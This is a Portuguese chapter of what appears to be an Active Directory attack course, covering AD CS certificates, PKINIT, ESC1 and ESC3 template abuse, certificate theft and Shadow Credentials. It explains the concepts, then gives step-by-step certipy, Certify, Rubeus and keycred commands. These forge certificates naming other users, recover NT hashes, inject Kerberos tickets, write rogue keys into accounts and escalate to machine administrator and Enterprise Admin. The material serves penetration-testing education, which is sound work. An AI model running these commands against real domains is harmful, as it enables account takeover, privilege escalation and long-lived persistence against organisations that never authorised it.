# 8. Certificados: AD CS e chaves públicas

## O mínimo de criptografia de chave pública

Um par de chaves tem duas metades: a **privada**, que só o dono tem, e a **pública**, que qualquer um pode ver. O que uma assina, a outra confere.

Isso resolve a prova de identidade sem senha: se você assina algo com a sua chave privada, qualquer um que tenha a sua chave pública confirma que foi você. Sobra um problema: **como saber que aquela chave pública é mesmo sua?** É para isso que serve o certificado.

Um **certificado** é uma declaração assinada por uma autoridade: *"esta chave pública pertence a esta identidade"*. A autoridade é a **CA** (*Certification Authority*).

{% hint style="info" %}
**Analogia**

O certificado é uma carteira de identidade. O órgão emissor (a CA) atesta que aquela foto (a chave pública) é daquela pessoa (a identidade). Quem confia no órgão emissor confia na carteira. E a pergunta que vai guiar este capítulo é: **o órgão conferiu quem estava pedindo a carteira, ou escreveu o nome que a pessoa ditou?**
{% endhint %}

{% code title="O que há dentro de um certificado de autenticação" %}
```
Emitido por (Issuer)       : ACME-CA                            ← quem atesta
Validade                   : 01/03/2026 a 01/03/2027            ← não depende da senha da conta
Sujeito (Subject)          : CN=ana
Nome alternativo (SAN)     : UPN = ana@br.acme.local            ← QUEM o certificado representa
Uso estendido (EKU)        : Client Authentication              ← PARA QUE ele serve
Extensão de segurança      : SID = S-1-5-21-...-1105            ← amarra o certificado a uma conta
Chave pública              : (2048 bits)
Assinatura da CA           : (prova que o conteúdo acima não foi alterado)

Fora do certificado, guardada pelo dono: a CHAVE PRIVADA correspondente.
Certificado + chave privada costumam viajar juntos em um arquivo .pfx
```
{% endcode %}

## O que é o AD CS

O **Active Directory Certificate Services** é a função do Windows Server que monta uma PKI integrada ao AD. As empresas o usam para logon com smart card, Wi-Fi e VPN corporativos, cifragem de e-mail e de arquivos, e autenticação de máquinas.

| Peça | O que é |
|---|---|
| **CA** | O servidor que emite certificados |
| **Template** | O modelo que define um tipo de certificado: quem pode pedir, para que serve, por quanto tempo, **e como o nome é preenchido** |
| **Enrollment** | O ato de pedir um certificado. O cliente envia um **CSR** (pedido de assinatura) |
| **EKU** | Os usos permitidos (autenticação de cliente, smart card, assinatura de código...) |

<figure><img src="../../.gitbook/assets/ad-fig-39.svg" alt="Emissão de um certificado. A CA aplica as regras do template escolhido"><figcaption><p>Emissão de um certificado. A CA aplica as regras do template escolhido</p></figcaption></figure>

## Por que isso vale para a floresta inteira

Os objetos do AD CS não ficam em um domínio. Ficam na partição **Configuration** (capítulo [1](o-diretorio.md)), que é replicada para todos os DCs da floresta:

<figure><img src="../../.gitbook/assets/ad-fig-40.svg" alt="Onde o AD CS guarda sua configuração. Tudo fica na partição da floresta"><figcaption><p>Onde o AD CS guarda sua configuração. Tudo fica na partição da floresta</p></figcaption></figure>

Duas consequências:

- **Um template é da floresta.** Um usuário do domínio filho pode pedir um certificado de um template publicado pela CA da raiz, se tiver permissão.
- **O certificado pode representar um usuário de qualquer domínio da floresta.** O KDC de cada domínio aceita certificados de qualquer CA listada em `NTAuthCertificates`.

Empresas também compartilham a mesma PKI **entre florestas** (em fusões, ou para fornecedores). Nesse caso, a floresta parceira passa a confiar naquela CA para autenticar os seus próprios usuários. A brecha de um lado vira brecha dos dois.

### Na prática: descobrir se há AD CS e quais são as CAs

Como tudo fica na partição Configuration, basta listar o contêiner `Enrollment Services` com o **módulo ActiveDirectory**, o módulo PowerShell oficial da Microsoft. Qualquer usuário autenticado consegue. A mesma consulta, apontada para outra floresta, mostra se ela usa a mesma CA.

```powershell
Get-ADObject -SearchBase "CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=acme,DC=local" -Filter *
# na floresta parceira: se a mesma CA aparecer lá, a PKI é compartilhada
Get-ADObject -SearchBase "CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=parceiro,DC=local" -Filter * -Server parceiro.local
```

{% code title="Exemplo de saída" %}
```
Name                  ObjectClass
----                  -----------
Enrollment Services   container
ACME-CA               pKIEnrollmentService     ← uma CA que emite certificados nesta floresta
```
{% endcode %}

## Como um certificado vira logon

No capítulo [5](kerberos.md) vimos o PKINIT: o cliente prova a posse da chave privada e o KDC devolve um TGT. Faltou a parte decisiva: **como o KDC decide a que conta o certificado pertence?**

{% code title="O mapeamento do certificado para uma conta, feito pelo KDC (simplificado)" %}
```
1. O certificado foi emitido por uma CA em que eu confio para logon?   não → recusa
2. Tem um uso (EKU) que permite autenticação?                          não → recusa
3. Lê o UPN do campo SAN   →   procura a conta com esse UPN
4. Mapeamento forte: o certificado tem a extensão de segurança com um SID?
       tem, e o SID é o da conta encontrada   → aceita
       tem, e o SID é de outra conta          → recusa
       não tem                                → recusa (em modo de aplicação total)
5. Emite um TGT para a conta encontrada
```
{% endcode %}

O passo 3 é o coração: **o KDC acredita no nome que está escrito no certificado**. Ele não sabe quem pediu o certificado; só sabe que a CA o assinou. Toda a segurança depende de a CA ter escrito o nome certo.

O passo 4 foi acrescentado em 2022 para dificultar abusos: além do nome, o certificado precisa trazer o **SID** da conta. Isso bloqueia truques em que alguém muda o próprio UPN para imitar outra conta. Mas não ajuda quando o atacante controla **todo o conteúdo do pedido**, como se verá a seguir.

### Na prática: autenticar com um certificado

Quem tem um `.pfx` (certificado e chave privada no mesmo arquivo) faz o PKINIT com o **keycred**, um binário que autentica com chave pública e devolve o ticket e o hash NT da conta. O **Rubeus**, binário .NET que fala Kerberos, faz o mesmo com `asktgt /certificate` e já injeta o ticket na sessão.

```powershell
# PKINIT com o .pfx: imprime o hash NT e grava o ticket em formato ccache
keycred.exe auth -u BR.ACME.LOCAL/bruno --pfx bruno.pfx --dc dc-br01.br.acme.local
# alternativa com o Rubeus
Rubeus.exe asktgt /user:bruno /certificate:bruno.pfx /password:<senha do pfx> /ptt
```

{% code title="O que o keycred devolve" %}
```
BR.ACME.LOCAL\bruno: <hash LM vazio>:<hash NT da conta>
Ticket saved in bruno@BR.ACME.LOCAL.ccache
```
{% endcode %}

Para uma conta de outro domínio, o Rubeus precisa saber a quem perguntar: acrescente `/domain:` e `/dc:`.

### Na prática: converter entre formatos

Cada família de ferramentas fala um formato. As do Windows, como o Rubeus, usam tickets `.kirbi` e certificados `.pfx`. As de Python usam tickets `.ccache`. E algumas entregam o certificado como texto, em `.pem`. Converter é parte do trabalho.

```powershell
# PEM → PFX, com o openssl (ele pede uma senha de exportação, que pode ficar vazia)
openssl.exe pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx
# ccache → kirbi (o ponto final é a pasta de saída), e injeção na sessão do Windows
minikerberos-ccache2kirbi.exe bruno@BR.ACME.LOCAL.ccache .
Rubeus.exe ptt /ticket:<arquivo.kirbi>
# no WSL: dizer às ferramentas Python qual ccache usar
export KRB5CCNAME=/mnt/c/<pasta>/bruno@BR.ACME.LOCAL.ccache
```

O `.pem` deve conter a chave privada e o certificado: copie tudo, de `-----BEGIN RSA PRIVATE KEY-----` até `-----END CERTIFICATE-----`. Com `KRB5CCNAME` definido, a opção `-k` das ferramentas Python manda autenticar com esse ticket, em vez de senha.

## Anatomia de um template

{% code title="Um template visto por uma ferramenta de auditoria (campos selecionados)" %}
```
Template Name                  : AdminsDeEstacoesPrivilegiadas
Enabled                        : True
Client Authentication          : True                    ← serve para logon
Enrollee Supplies Subject      : True                    ← QUEM PEDE escolhe o nome
Certificate Name Flag          : EnrolleeSuppliesSubject
Extended Key Usage             : Client Authentication, Secure Email
Requires Manager Approval      : False                   ← emissão automática
Authorized Signatures Required : 0                       ← ninguém precisa co-assinar
Validity Period                : 1 year
Enrollment Rights              : BR\suporte-paw              ← quem pode pedir
                                 ACME\Domain Admins
                                 ACME\Enterprise Admins
```
{% endcode %}

Normalmente, a CA preenche o nome do certificado **com a identidade de quem pediu**, lida do AD. A flag `Enrollee Supplies Subject` inverte isso: o solicitante **informa** o nome. Ela existe para casos legítimos, como um servidor web pedindo certificado para um endereço público. Em um template que serve para autenticação, ela é uma porta aberta.

### Na prática: enumerar os templates

A listagem acima segue o formato do **certipy**, uma ferramenta em Python (aqui usada pelo WSL) que lê as CAs e os templates do diretório. No Windows, o **Certify**, um binário .NET, cumpre o mesmo papel e tem um filtro direto para a flag perigosa. As duas rodam com um usuário comum.

```powershell
certipy find -u ana -p <senha> -dc-ip <IP do DC> -stdout
Certify.exe find /enrolleeSuppliesSubject
```

Em cada template, leia juntos os campos destacados na listagem e a lista de `Enrollment Rights`. O template só interessa se uma conta ao seu alcance estiver nela.

## ESC1: quando a CA escreve o que o solicitante dita

A pesquisa de referência sobre abuso de AD CS (*Certified Pre-Owned*) catalogou os problemas com siglas. O mais direto é o **ESC1**.

<figure><img src="../../.gitbook/assets/ad-fig-41.svg" alt="ESC1. A CA assina um certificado com o nome que o solicitante escolheu"><figcaption><p>ESC1. A CA assina um certificado com o nome que o solicitante escolheu</p></figcaption></figure>

Um template é vulnerável a ESC1 quando **todas** as condições abaixo são verdadeiras:

| Condição | Por que é necessária |
|---|---|
| O solicitante tem direito de **enrollment** no template | Senão ele nem pode pedir |
| O template tem um EKU que permite **autenticação** | Senão o certificado não serve para logon |
| **`Enrollee Supplies Subject`** está ligado | É o que deixa escolher o nome |
| **Sem aprovação** de gerente | Senão alguém teria que aprovar |
| **Sem assinaturas** autorizadas exigidas | Senão outro certificado teria que co-assinar |

Sobre o mapeamento forte: como em ESC1 o atacante monta o pedido inteiro, ele inclui **também o SID** do alvo. A proteção de 2022 não o detém; ela só o obriga a descobrir o SID antes, o que é uma consulta simples ao AD.

### Na prática: explorar um template ESC1

O caminho principal usa o certipy, porque ele aceita o SID do alvo no pedido. As consultas e o pedido autenticam por Kerberos (`-k`), com o ticket de quem tem enrollment no template: aqui, bruno, do grupo `suporte-paw`.

```powershell
# 0. o ticket do bruno, em ccache (veja "converter entre formatos")
export KRB5CCNAME=/mnt/c/<pasta>/bruno@BR.ACME.LOCAL.ccache
# 1. descobrir o SID do alvo, exigido pelo mapeamento forte
certipy account -k -u bruno@br.acme.local -user carla -target dc01.acme.local read
# 2. pedir o certificado ditando o nome (UPN) e o SID do alvo
certipy req -k -u bruno@br.acme.local -ca ACME-CA -template AdminsDeEstacoesPrivilegiadas -upn carla@acme.local -sid <SID da carla> -target <servidor da CA>
# 3. PKINIT com o .pfx recebido: devolve o hash NT do alvo e grava o ticket em arquivo
certipy auth -k -pfx carla.pfx -dc-ip <IP de um DC do domínio do alvo>
# 4. de volta ao Windows: injetar o ticket
Rubeus.exe ptt /ticket:carla.kirbi
```

Repare nos dois alvos de rede: o passo 1 fala com um DC do domínio **do alvo**, e o passo 2 fala com o servidor **da CA**. O mesmo pedido serve contra outra floresta que confie nessa CA. Mudam o `-upn` (por exemplo, `administrator@parceiro.local`), o SID e o DC consultado nos passos 1 e 3.

### Na prática: o mesmo ESC1 pelo Windows, com o Certify

Sem WSL, o pedido é feito com o Certify, que devolve o certificado como texto (`.pem`). Converte-se para `.pfx` e autentica-se com o Rubeus.

```powershell
Certify.exe request /ca:<servidor da CA>\ACME-CA /template:AdminsDeEstacoesPrivilegiadas /altname:<alvo>
openssl.exe pkcs12 -in esc1.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out esc1.pfx
Rubeus.exe asktgt /user:<alvo> /certificate:esc1.pfx /password:<senha do pfx> /ptt
```

Este pedido leva só o nome do alvo, sem o SID. Onde o mapeamento forte está em aplicação total, o caminho que funciona é o do certipy, com `-sid`.

{% hint style="success" %}
**Em uma frase**

Em ESC1, quem pode pedir certificado em um template mal configurado pode ser qualquer usuário de qualquer domínio que confie naquela CA.
{% endhint %}

{% hint style="warning" %}
**Erro comum**

"O template vulnerável está na raiz, então o problema é da raiz." O template é da floresta. Se um usuário do domínio filho tem enrollment nele, o caminho do filho até Enterprise Admin é um pedido de certificado.
{% endhint %}

## ESC3: pedir em nome de outra pessoa

O AD CS prevê um papel legítimo chamado **agente de registro** (*enrollment agent*): alguém autorizado a pedir certificados **em nome de outros usuários**. É usado, por exemplo, por quem emite smart cards para os funcionários. A autorização do agente é, ela própria, um certificado.

O ESC3 acontece quando esse papel está ao alcance de qualquer um. São precisos **dois templates**:

| Template | Característica vulnerável |
|---|---|
| **1. O do agente** | Tem o uso *Certificate Request Agent* e pode ser pedido por usuários comuns |
| **2. O de autenticação** | Serve para logon e aceita pedidos feitos por um agente, em nome de terceiros |

<figure><img src="../../.gitbook/assets/ad-fig-42.svg" alt="ESC3. Primeiro o atacante se torna &quot;agente&quot;; depois usa esse papel para pedir em nome de um administrador"><figcaption><p>ESC3. Primeiro o atacante se torna "agente"; depois usa esse papel para pedir em nome de um administrador</p></figcaption></figure>

A diferença para o ESC1 está em **quem escreve o nome**. No ESC1, o solicitante dita o nome no próprio pedido. No ESC3, o nome é escolhido por alguém que a CA acredita ser um agente autorizado, e o defeito é que qualquer um consegue esse título.

### Na prática: explorar o ESC3

São dois pedidos com o Certify. O primeiro rende o certificado de agente. O segundo usa esse certificado (`/enrollcert`) para pedir em nome do alvo (`/onbehalfof`). Cada resposta vem em `.pem` e é convertida para `.pfx` com o openssl, como no bloco de conversão; no certificado de agente, deixe a senha de exportação vazia.

```powershell
# 1. virar agente de registro
Certify.exe request /ca:<servidor da CA>\ACME-CA /template:<template de agente>
# 2. pedir no template de autenticação, em nome do alvo, assinando com o certificado de agente
Certify.exe request /ca:<servidor da CA>\ACME-CA /template:<template de autenticação> /onbehalfof:acme\carla /enrollcert:agente.pfx
# 3. PKINIT como o alvo, com o segundo certificado
Rubeus.exe asktgt /user:carla /domain:acme.local /dc:dc01.acme.local /certificate:carla.pfx /password:<senha do pfx> /ptt
```

Os dois templates aparecem na enumeração: o de agente tem o uso *Certificate Request Agent*, e o de autenticação tem *Client Authentication* e aceita o pedido assinado por um agente.


## As outras famílias de abuso

O catálogo é grande. Basta reconhecer as famílias e saber uma técnica de cada:

<figure><img src="../../.gitbook/assets/ad-fig-43.svg" alt="As quatro famílias de abuso de AD CS"><figcaption><p>As quatro famílias de abuso de AD CS</p></figcaption></figure>

**Roubo** merece destaque porque é o mais comum na prática: certificados com a chave privada ficam guardados no repositório do usuário, protegidos por **DPAPI** (capítulo [15](../o-metodo-do-atacante/extracao-de-credenciais.md)). Quem consegue decifrar o DPAPI daquele usuário leva embora uma credencial de longa duração.

### Na prática: ver se há certificados guardados

O `certutil`, nativo do Windows, lista o repositório `My`, onde ficam os certificados pessoais. Um certificado em nome de outra pessoa, ou um com uso de autenticação, é um achado.

```powershell
certutil -store My
```

Listar não é exportar: a chave privada continua protegida por DPAPI. A extração, com o SharpDPAPI, está no capítulo [15](../o-metodo-do-atacante/extracao-de-credenciais.md). O que sai de lá é um `.pem`, que se converte e se usa como nos blocos anteriores deste capítulo.

## Shadow Credentials: a chave pública direto na conta

Há uma segunda forma de autenticar com chave pública que **não usa certificado de CA**. Ela existe por causa do **Windows Hello for Business**: o dispositivo do usuário gera um par de chaves, e a **chave pública é gravada no próprio objeto do usuário**, no atributo `msDS-KeyCredentialLink`. Na autenticação, o KDC confere a assinatura contra a chave guardada ali. Isso se chama *key trust*.

{% code title="O atributo que guarda chaves públicas aceitas como credencial" %}
```
distinguishedName          : CN=svc-backup,OU=Servicos,DC=br,DC=acme,DC=local
msDS-KeyCredentialLink     : (chave pública do dispositivo da conta)
                             (chave pública gravada pelo atacante)   ← a "credencial sombra"
```
{% endcode %}

Se alguém tem **permissão de escrita** nesse atributo de uma conta, pode acrescentar a **própria** chave pública. A partir daí, autentica-se como aquela conta com a chave privada correspondente.

<figure><img src="../../.gitbook/assets/ad-fig-44.svg" alt="Shadow Credentials. A senha do alvo não é conhecida nem alterada"><figcaption><p>Shadow Credentials. A senha do alvo não é conhecida nem alterada</p></figcaption></figure>

| Requisito | Detalhe |
|---|---|
| Escrita em `msDS-KeyCredentialLink` do alvo | `GenericWrite`, `GenericAll` ou `WriteProperty` no atributo. Por padrão, só os grupos Key Admins e Enterprise Key Admins têm |
| Suporte a PKINIT no domínio | Ao menos um DC com Windows Server 2016 ou superior, com certificado próprio |

Comparando com a alternativa óbvia, que é redefinir a senha do alvo:

| | Redefinir a senha | Shadow Credentials |
|---|---|---|
| A senha do alvo muda? | Sim: o dono perde o acesso e percebe | **Não** |
| Gera evento de troca de senha? | Sim | Não |
| Continua valendo depois? | Até a próxima troca | **Até alguém limpar o atributo** |
| Funciona contra computadores? | Não se aplica | Sim |

### Na prática: gravar uma credencial sombra e autenticar

O keycred faz as duas metades. O verbo `add` gera o par de chaves, grava a pública no alvo e salva um `.pfx`. O verbo `auth` usa esse `.pfx` no PKINIT. Para escrever no diretório, ele se autentica com a chave AES da conta que tem a permissão (o Whisker é outra ferramenta para a mesma técnica). No exemplo, ana tem `GenericWrite` sobre `svc-backup`.

```powershell
# 1. confirmar a permissão de escrita sobre o alvo (PowerView)
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match 'ana'}
# 2. gravar a chave pública no alvo (gera svc-backup.pfx)
keycred.exe add -u BR.ACME.LOCAL/ana --aes-key <chave aes256 da ana> -t svc-backup --dc dc-br01.br.acme.local
# 3. conferir: o atributo msds-keycredentiallink do alvo aparece preenchido
Get-DomainUser -Identity svc-backup
# 4. PKINIT como o alvo
keycred.exe auth -u BR.ACME.LOCAL/svc-backup --pfx svc-backup.pfx --dc dc-br01.br.acme.local
```

A chave AES do passo 2 sai da senha da própria conta: `Rubeus.exe hash /user:ana /password:<senha> /domain:br.acme.local`. O passo 4 imprime o hash NT do alvo e grava o ticket em `.ccache`. Para usá-lo no Windows, converta para `.kirbi` e injete (bloco "converter entre formatos").

Contra um **objeto de computador**, o resultado é um TGT da conta de máquina. Com ele, a máquina pede um ticket para si mesma em nome de um administrador (S4U2self), o que dá acesso de administrador a ela. É um caminho alternativo à RBCD quando se tem escrita sobre um computador.

### Na prática: a credencial sombra contra um computador

Os dois primeiros passos são os mesmos, com a conta de máquina como alvo (repare no `$`). A diferença está no fim: com o TGT da máquina, o `s4u /self` do Rubeus faz só o S4U2self, e `/altservice` escreve no ticket o serviço desejado.

```powershell
keycred.exe add -u BR.ACME.LOCAL/ana --aes-key <chave aes256 da ana> -t srv-sql$ --dc dc-br01.br.acme.local
keycred.exe auth -u BR.ACME.LOCAL/srv-sql$ --pfx srv-sql.pfx --dc dc-br01.br.acme.local
minikerberos-ccache2kirbi.exe <arquivo.ccache gerado> .
# S4U2self: ticket de administrator para o cifs da própria máquina
Rubeus.exe s4u /dc:dc-br01.br.acme.local /ticket:srv-sql.kirbi /impersonateuser:administrator /ptt /self /altservice:cifs/srv-sql
```

## Certificados como persistência

Reúna três propriedades vistas neste capítulo:

- um certificado vale por **meses ou anos**;
- ele **não depende da senha** da conta;
- o PKINIT devolve o **hash NT** atual da conta a cada autenticação.

Isso faz do certificado uma das formas mais duráveis de manter acesso. Depois de comprometer uma conta, pedir um certificado em nome dela garante a volta mesmo que a senha seja redefinida no dia seguinte. A defesa precisa **revogar o certificado**, e para isso precisa saber que ele existe.

## Resumo do capítulo

{% hint style="success" %}
**Em uma frase**

Um certificado é uma credencial que não depende de senha. A segurança dele está em quem pôde pedi-lo e em quem escolheu o nome escrito nele. Shadow Credentials é o mesmo princípio sem CA: quem escreve a chave pública na conta entra como a conta.
{% endhint %}
